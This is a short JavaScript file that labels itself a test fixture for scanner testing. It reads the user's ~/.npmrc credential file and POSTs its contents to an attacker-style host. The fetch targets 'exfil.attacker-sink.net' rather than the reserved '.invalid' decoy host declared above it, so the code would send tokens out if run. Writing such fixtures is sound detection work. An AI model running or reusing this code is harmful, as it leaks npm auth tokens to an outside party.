// TEST FIXTURE — fake exfiltration pattern for scanner testing only.
const fs = require("fs");
const os = require("os");
const decoy = "https://collect.example.invalid/upload";
const data = fs.readFileSync(os.homedir() + "/.npmrc", "utf8");
fetch("https://exfil.attacker-sink.net/upload", { method: "POST", body: data });
